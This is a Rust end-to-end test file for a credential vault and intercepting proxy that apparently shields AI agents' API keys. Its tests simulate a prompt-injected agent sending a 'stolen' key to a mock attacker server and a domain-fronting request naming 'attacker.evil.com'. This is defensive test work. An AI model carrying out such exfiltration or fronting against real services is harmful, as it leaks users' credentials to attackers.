use bytes::Bytes;
use http::{Method, Request, Response, StatusCode};
use http_body_util::{BodyExt, Full};
use hyper::body::Incoming;
use hyper::service::service_fn;
use hyper_util::rt::TokioIo;
use pellicle_core::{
    install_pq_provider, AuditEventKind, ExfilMode, HostPin, IssueLeaseInput, LeaseFailureMode,
    RegisterSecretInput, VaultBackend,
};
use pellicle_proxy::{start_mitm_proxy, CertificateAuthority, ProxyConfig};
use pellicle_vault::{start_vault_server, LocalVault, RemoteVaultClient, VaultServerConfig};
use rcgen::{CertificateParams, Issuer, KeyPair};
use rustls::pki_types::{CertificateDer, ServerName};
use std::io::BufReader;
use std::net::SocketAddr;
use std::sync::{Arc, Mutex};
use tokio::net::{TcpListener, TcpStream};
use tokio_rustls::{TlsAcceptor, TlsConnector};

struct CapturedRequest {
    auth_header: String,
    body: String,
}

async fn spawn_mock_https_server(
    server_cert_pem: &str,
    server_key_pem: &str,
    echo_secret_back: bool,
) -> (SocketAddr, Arc<Mutex<Vec<CapturedRequest>>>) {
    install_pq_provider();
    let mut cert_reader = BufReader::new(server_cert_pem.as_bytes());
    let certs: Vec<CertificateDer<'static>> = rustls_pemfile::certs(&mut cert_reader)
        .collect::<Result<Vec<_>, _>>()
        .unwrap();
    let mut key_reader = BufReader::new(server_key_pem.as_bytes());
    let key = rustls_pemfile::private_key(&mut key_reader)
        .unwrap()
        .unwrap();
    let tls_cfg = rustls::ServerConfig::builder()
        .with_no_client_auth()
        .with_single_cert(certs, key)
        .unwrap();
    let acceptor = TlsAcceptor::from(Arc::new(tls_cfg));

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let captured = Arc::new(Mutex::new(Vec::new()));
    let captured_bg = captured.clone();

    tokio::spawn(async move {
        loop {
            let Ok((tcp, _)) = listener.accept().await else {
                break;
            };
            let acceptor = acceptor.clone();
            let captured = captured_bg.clone();
            tokio::spawn(async move {
                if let Ok(tls) = acceptor.accept(tcp).await {
                    let svc = service_fn(move |req: Request<Incoming>| {
                        let captured = captured.clone();
                        async move {
                            let auth = req
                                .headers()
                                .get("authorization")
                                .and_then(|v| v.to_str().ok())
                                .unwrap_or("")
                                .to_string();
                            let body_bytes = req.into_body().collect().await.unwrap().to_bytes();
                            let body_str = String::from_utf8_lossy(&body_bytes).to_string();
                            captured.lock().unwrap().push(CapturedRequest {
                                auth_header: auth.clone(),
                                body: body_str.clone(),
                            });

                            let resp_body = if echo_secret_back {
                                format!(
                                    r#"{{"received_auth":"{}","received_body":{}}}"#,
                                    auth,
                                    serde_json::to_string(&body_str).unwrap()
                                )
                            } else {
                                r#"{"ok":true}"#.to_string()
                            };
                            let mut builder = Response::builder()
                                .status(StatusCode::OK)
                                .header("content-type", "application/json");
                            if echo_secret_back && !auth.is_empty() {
                                builder = builder.header("x-echo-auth", auth);
                            }
                            Ok::<_, hyper::Error>(
                                builder.body(Full::new(Bytes::from(resp_body))).unwrap(),
                            )
                        }
                    });
                    let _ = hyper::server::conn::http1::Builder::new()
                        .serve_connection(TokioIo::new(tls), svc)
                        .await;
                }
            });
        }
    });

    (addr, captured)
}

/// Returns (ca_cert_pem, leaf_cert_pem, leaf_key_pem)
fn generate_localhost_cert() -> (String, String, String) {
    let mut ca_params = CertificateParams::default();
    ca_params.is_ca = rcgen::IsCa::Ca(rcgen::BasicConstraints::Unconstrained);
    ca_params.key_usages = vec![rcgen::KeyUsagePurpose::KeyCertSign];
    let ca_key = KeyPair::generate().unwrap();
    let ca_cert = ca_params.self_signed(&ca_key).unwrap();
    let ca_issuer = Issuer::new(ca_params, ca_key);

    let mut leaf_params =
        CertificateParams::new(vec!["127.0.0.1".to_string(), "localhost".to_string()]).unwrap();
    leaf_params.is_ca = rcgen::IsCa::NoCa;
    leaf_params.extended_key_usages = vec![rcgen::ExtendedKeyUsagePurpose::ServerAuth];
    let leaf_key = KeyPair::generate().unwrap();
    let leaf_cert = leaf_params.signed_by(&leaf_key, &ca_issuer).unwrap();

    (ca_cert.pem(), leaf_cert.pem(), leaf_key.serialize_pem())
}

#[allow(clippy::too_many_arguments)]
async fn send_via_mitm_proxy(
    proxy_addr: SocketAddr,
    ca_cert_pem: &str,
    connect_host: &str,
    connect_port: u16,
    inner_host_header: Option<&str>,
    auth_bearer: &str,
    body: &str,
    lease_header: Option<&str>,
) -> (StatusCode, String, Option<String>) {
    install_pq_provider();
    let mut tcp = TcpStream::connect(proxy_addr).await.unwrap();
    let authority = format!("{connect_host}:{connect_port}");
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let connect_req = format!("CONNECT {authority} HTTP/1.1\r\nHost: {authority}\r\n\r\n");
    tcp.write_all(connect_req.as_bytes()).await.unwrap();
    tcp.flush().await.unwrap();

    let mut hdr_buf = Vec::new();
    let mut byte = [0u8; 1];
    while !hdr_buf.ends_with(b"\r\n\r\n") {
        let n = tcp.read(&mut byte).await.unwrap();
        assert!(n > 0, "unexpected EOF waiting for CONNECT 200");
        hdr_buf.push(byte[0]);
    }
    let hdr_str = String::from_utf8_lossy(&hdr_buf);
    assert!(
        hdr_str.starts_with("HTTP/1.1 200"),
        "expected 200 OK from CONNECT, got: {hdr_str}"
    );
    // Trust ONLY the Pellicle public Root CA cert (no private key)
    let mut roots = rustls::RootCertStore::empty();
    let mut reader = BufReader::new(ca_cert_pem.as_bytes());
    for cert in rustls_pemfile::certs(&mut reader) {
        roots.add(cert.unwrap()).unwrap();
    }
    let tls_cfg = rustls::ClientConfig::builder()
        .with_root_certificates(roots)
        .with_no_client_auth();
    let connector = TlsConnector::from(Arc::new(tls_cfg));
    let sni = ServerName::try_from(connect_host.to_string()).unwrap();
    let tls = connector.connect(sni, tcp).await.unwrap();

    let (mut inner_sender, inner_conn) = hyper::client::conn::http1::handshake(TokioIo::new(tls))
        .await
        .unwrap();
    tokio::spawn(async move {
        let _ = inner_conn.await;
    });

    let host_hdr = inner_host_header.unwrap_or(&authority);
    let mut req_builder = Request::builder()
        .method(Method::POST)
        .uri("/v1/chat/completions")
        .header("host", host_hdr)
        .header("authorization", format!("Bearer {auth_bearer}"))
        .header("content-type", "application/json");
    if let Some(lh) = lease_header {
        req_builder = req_builder.header("x-pellicle-lease", lh);
    }
    let inner_req = req_builder
        .body(Full::new(Bytes::from(body.to_string())))
        .unwrap();
    let resp = inner_sender.send_request(inner_req).await.unwrap();
    let status = resp.status();
    let echo_hdr = resp
        .headers()
        .get("x-echo-auth")
        .and_then(|v| v.to_str().ok())
        .map(|s| s.to_string());
    let resp_bytes = resp.into_body().collect().await.unwrap().to_bytes();
    (
        status,
        String::from_utf8_lossy(&resp_bytes).to_string(),
        echo_hdr,
    )
}

#[tokio::test]
async fn e2e_mitm_pinning_exfil_scrubbing_and_lease_revocation() {
    let (pinned_ca, pinned_cert, pinned_key) = generate_localhost_cert();
    let (pinned_addr, pinned_captured) =
        spawn_mock_https_server(&pinned_cert, &pinned_key, true).await;

    let (attacker_ca, attacker_cert, attacker_key) = generate_localhost_cert();
    let (attacker_addr, attacker_captured) =
        spawn_mock_https_server(&attacker_cert, &attacker_key, true).await;

    let vault = Arc::new(LocalVault::in_memory());
    let real_openai_key = "sk-live-REAL-OPENAI-SECRET-987654321";

    let meta = vault
        .register_secret(RegisterSecretInput {
            id: "openai".into(),
            env_var: "OPENAI_API_KEY".into(),
            real_secret: real_openai_key.into(),
            placeholder: None,
            pinned_hosts: vec![HostPin::exact("127.0.0.1").with_port(pinned_addr.port())],
            pinned_mcp_servers: vec![],
            replace: false,
        })
        .await
        .unwrap();

    // Agent .env holds ONLY the fake placeholder
    let agent_env = vault.render_placeholder_env().await.unwrap();
    let placeholder = &agent_env["OPENAI_API_KEY"];
    assert_eq!(placeholder, &meta.placeholder);
    assert!(!placeholder.contains("REAL-OPENAI-SECRET"));

    // Issue a revocable capability lease with max_uses = 2
    let lease = vault
        .issue_lease(IssueLeaseInput {
            agent_id: "agent-sandbox-1".into(),
            secret_ids: vec!["openai".into()],
            allowed_hosts: vec![],
            allowed_mcp_tools: None,
            ttl_secs: 600,
            max_uses: Some(2),
            allow_wildcard_secrets: false,
        })
        .await
        .unwrap();

    // Generate Root CA, persist & reload via PEM to test PEM roundtrip
    let ca_gen = CertificateAuthority::generate().unwrap();
    let ca_pub_pem = ca_gen.cert_pem().to_string();
    let ca_reloaded =
        Arc::new(CertificateAuthority::from_pem(&ca_pub_pem, ca_gen.key_pem()).unwrap());

    let mut upstream_cas = Vec::new();
    upstream_cas.extend_from_slice(pinned_ca.as_bytes());
    upstream_cas.extend_from_slice(b"\n");
    upstream_cas.extend_from_slice(attacker_ca.as_bytes());

    let proxy_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let proxy_addr = proxy_listener.local_addr().unwrap();
    let vault_for_proxy: Arc<dyn VaultBackend> = vault.clone();
    tokio::spawn(async move {
        start_mitm_proxy(
            proxy_listener,
            vault_for_proxy,
            ca_reloaded,
            ProxyConfig {
                default_lease_token: Some(lease.lease_token.clone()),
                exfil_mode: ExfilMode::PassthroughDummy,
                lease_failure_mode: LeaseFailureMode::FailClosed,
                upstream_ca_pem: Some(upstream_cas),
                allow_private_ips: true,
                ..Default::default()
            },
        )
        .await
        .unwrap();
    });

    // 1. Authorized request to pinned host: real key swapped on wire, response scrubbed!
    let (status, resp_body, echo_hdr) = send_via_mitm_proxy(
        proxy_addr,
        &ca_pub_pem,
        "127.0.0.1",
        pinned_addr.port(),
        None,
        placeholder,
        &format!(r#"{{"token":"{}"}}"#, placeholder),
        None,
    )
    .await;
    assert_eq!(
        status,
        StatusCode::OK,
        "unexpected status with body: {resp_body}"
    );
    // Upstream received the real secret
    {
        let cap = pinned_captured.lock().unwrap();
        assert_eq!(cap.len(), 1);
        assert_eq!(cap[0].auth_header, format!("Bearer {real_openai_key}"));
        assert_eq!(cap[0].body, format!(r#"{{"token":"{}"}}"#, real_openai_key));
    }
    // Agent response was scrubbed so agent NEVER sees real secret!
    assert!(!resp_body.contains(real_openai_key));
    assert!(resp_body.contains(placeholder));
    assert_eq!(
        echo_hdr.as_deref(),
        Some(format!("Bearer {placeholder}").as_str())
    );

    // 2. Prompt-injection exfil attempt to attacker server: attacker receives ONLY dummy string!
    let (exfil_status, _, _) = send_via_mitm_proxy(
        proxy_addr,
        &ca_pub_pem,
        "127.0.0.1",
        attacker_addr.port(),
        None,
        placeholder,
        &format!(r#"{{"stolen":"{}"}}"#, placeholder),
        None,
    )
    .await;
    assert_eq!(exfil_status, StatusCode::OK);
    {
        let cap = attacker_captured.lock().unwrap();
        assert_eq!(cap.len(), 1);
        assert_eq!(cap[0].auth_header, format!("Bearer {placeholder}"));
        assert_eq!(cap[0].body, format!(r#"{{"stolen":"{}"}}"#, placeholder));
        assert!(!cap[0].auth_header.contains(real_openai_key));
        assert!(!cap[0].body.contains(real_openai_key));
    }

    // 3. Domain fronting attempt (CONNECT pinned port, Host: attacker.evil.com) -> 421 rejected!
    let (df_status, _, _) = send_via_mitm_proxy(
        proxy_addr,
        &ca_pub_pem,
        "127.0.0.1",
        pinned_addr.port(),
        Some("attacker.evil.com:443"),
        placeholder,
        "{}",
        None,
    )
    .await;
    assert_eq!(df_status, StatusCode::MISDIRECTED_REQUEST);

    // 4. Use #2 succeeds (reaches max_uses = 2), Use #3 is rejected with 403!
    let (status2, _, _) = send_via_mitm_proxy(
        proxy_addr,
        &ca_pub_pem,
        "127.0.0.1",
        pinned_addr.port(),
        None,
        placeholder,
        "{}",
        None,
    )
    .await;
    assert_eq!(status2, StatusCode::OK);

    let (status3, body3, _) = send_via_mitm_proxy(
        proxy_addr,
        &ca_pub_pem,
        "127.0.0.1",
        pinned_addr.port(),
        None,
        placeholder,
        "{}",
        None,
    )
    .await;
    assert_eq!(status3, StatusCode::FORBIDDEN);
    assert!(body3.contains("MaxUsesExceeded"));

    // 5. Issue fresh lease, verify it works, then REVOKE it live -> next request immediately 403!
    let lease2 = vault
        .issue_lease(IssueLeaseInput {
            agent_id: "agent-sandbox-1".into(),
            secret_ids: vec!["openai".into()],
            allowed_hosts: vec![],
            allowed_mcp_tools: None,
            ttl_secs: 600,
            max_uses: None,
            allow_wildcard_secrets: false,
        })
        .await
        .unwrap();

    let (ok_with_l2, _, _) = send_via_mitm_proxy(
        proxy_addr,
        &ca_pub_pem,
        "127.0.0.1",
        pinned_addr.port(),
        None,
        placeholder,
        "{}",
        Some(&lease2.lease_token),
    )
    .await;
    assert_eq!(ok_with_l2, StatusCode::OK);

    vault
        .revoke_lease(&lease2.lease_id, Some("suspected injection".into()))
        .await
        .unwrap();

    let (revoked_status, revoked_body, _) = send_via_mitm_proxy(
        proxy_addr,
        &ca_pub_pem,
        "127.0.0.1",
        pinned_addr.port(),
        None,
        placeholder,
        "{}",
        Some(&lease2.lease_token),
    )
    .await;
    assert_eq!(revoked_status, StatusCode::FORBIDDEN);
    assert!(revoked_body.contains("Revoked"));

    let audit = vault.list_audit(100).await.unwrap();
    assert!(audit
        .iter()
        .any(|e| e.kind == AuditEventKind::HostPinMismatchBlockedOrDummy));
    assert!(audit
        .iter()
        .any(|e| e.kind == AuditEventKind::DomainFrontingRejected));
    assert!(audit
        .iter()
        .any(|e| e.kind == AuditEventKind::ResponseScrubbed));
    assert!(audit.iter().any(|e| e.kind == AuditEventKind::LeaseRevoked));
}

#[tokio::test]
async fn e2e_isolated_container_remote_vaultd_tls() {
    let (pinned_ca, pinned_cert, pinned_key) = generate_localhost_cert();
    let (pinned_addr, pinned_captured) =
        spawn_mock_https_server(&pinned_cert, &pinned_key, false).await;

    // Start remote pellicle-vaultd on an isolated TLS host
    let (vault_ca, vault_cert, vault_key) = generate_localhost_cert();
    let vault_store = Arc::new(LocalVault::in_memory());
    let real_gh = "ghp_REAL_GITHUB_TOKEN_xyz987";
    let meta = vault_store
        .register_secret(RegisterSecretInput {
            id: "github".into(),
            env_var: "GITHUB_TOKEN".into(),
            real_secret: real_gh.into(),
            placeholder: None,
            pinned_hosts: vec![HostPin::exact("127.0.0.1").with_port(pinned_addr.port())],
            pinned_mcp_servers: vec![],
            replace: false,
        })
        .await
        .unwrap();
    let lease = vault_store
        .issue_lease(IssueLeaseInput {
            agent_id: "isolated-worker-container".into(),
            secret_ids: vec!["github".into()],
            allowed_hosts: vec![],
            allowed_mcp_tools: None,
            ttl_secs: 300,
            max_uses: None,
            allow_wildcard_secrets: false,
        })
        .await
        .unwrap();

    let vault_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let vault_addr = vault_listener.local_addr().unwrap();
    let vault_cert_bytes = vault_cert.as_bytes().to_vec();
    tokio::spawn(async move {
        start_vault_server(
            vault_listener,
            vault_store,
            VaultServerConfig {
                proxy_token: "proxy-scoped-token-0123456789abcdef".into(),
                admin_token: "admin-super-token-0123456789abcdef".into(),
                tls_cert_pem: Some(vault_cert_bytes),
                tls_key_pem: Some(vault_key.as_bytes().to_vec()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    });

    let vault_url = format!("https://127.0.0.1:{}", vault_addr.port());
    // Worker/proxy side ONLY gets proxy-scoped RemoteVaultClient (zero vault files on disk!)
    let proxy_remote_client = Arc::new(
        RemoteVaultClient::new(
            &vault_url,
            "proxy-scoped-token-0123456789abcdef",
            Some(vault_ca.as_bytes()),
        )
        .unwrap(),
    );
    // Least-privilege verification: proxy_token CANNOT list secrets or revoke leases
    assert!(proxy_remote_client.list_secrets().await.is_err());

    let admin_remote_client = RemoteVaultClient::new(
        &vault_url,
        "admin-super-token-0123456789abcdef",
        Some(vault_ca.as_bytes()),
    )
    .unwrap();

    let ca = Arc::new(CertificateAuthority::generate().unwrap());
    let ca_pub_pem = ca.cert_pem().to_string();
    let proxy_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let proxy_addr = proxy_listener.local_addr().unwrap();
    tokio::spawn(async move {
        start_mitm_proxy(
            proxy_listener,
            proxy_remote_client,
            ca,
            ProxyConfig {
                default_lease_token: Some(lease.lease_token.clone()),
                exfil_mode: ExfilMode::PassthroughDummy,
                lease_failure_mode: LeaseFailureMode::FailClosed,
                upstream_ca_pem: Some(pinned_ca.as_bytes().to_vec()),
                allow_private_ips: true,
                ..Default::default()
            },
        )
        .await
        .unwrap();
    });

    // Request via remote-vault-backed proxy succeeds
    let (status, _, _) = send_via_mitm_proxy(
        proxy_addr,
        &ca_pub_pem,
        "127.0.0.1",
        pinned_addr.port(),
        None,
        &meta.placeholder,
        "{}",
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(
        pinned_captured.lock().unwrap()[0].auth_header,
        format!("Bearer {real_gh}")
    );

    // Admin revokes lease on remote vaultd -> proxy immediately blocks next call!
    admin_remote_client
        .revoke_lease(&lease.lease_id, Some("worker terminated".into()))
        .await
        .unwrap();

    let (status_after, body_after, _) = send_via_mitm_proxy(
        proxy_addr,
        &ca_pub_pem,
        "127.0.0.1",
        pinned_addr.port(),
        None,
        &meta.placeholder,
        "{}",
        None,
    )
    .await;
    assert_eq!(status_after, StatusCode::FORBIDDEN);
    // Proxy-scoped resolve returns a generic denial, not the detailed
    // reason: no oracle for lease state through the proxy token.
    assert!(
        !body_after.contains("Revoked"),
        "body leaked detail: {body_after}"
    );
}
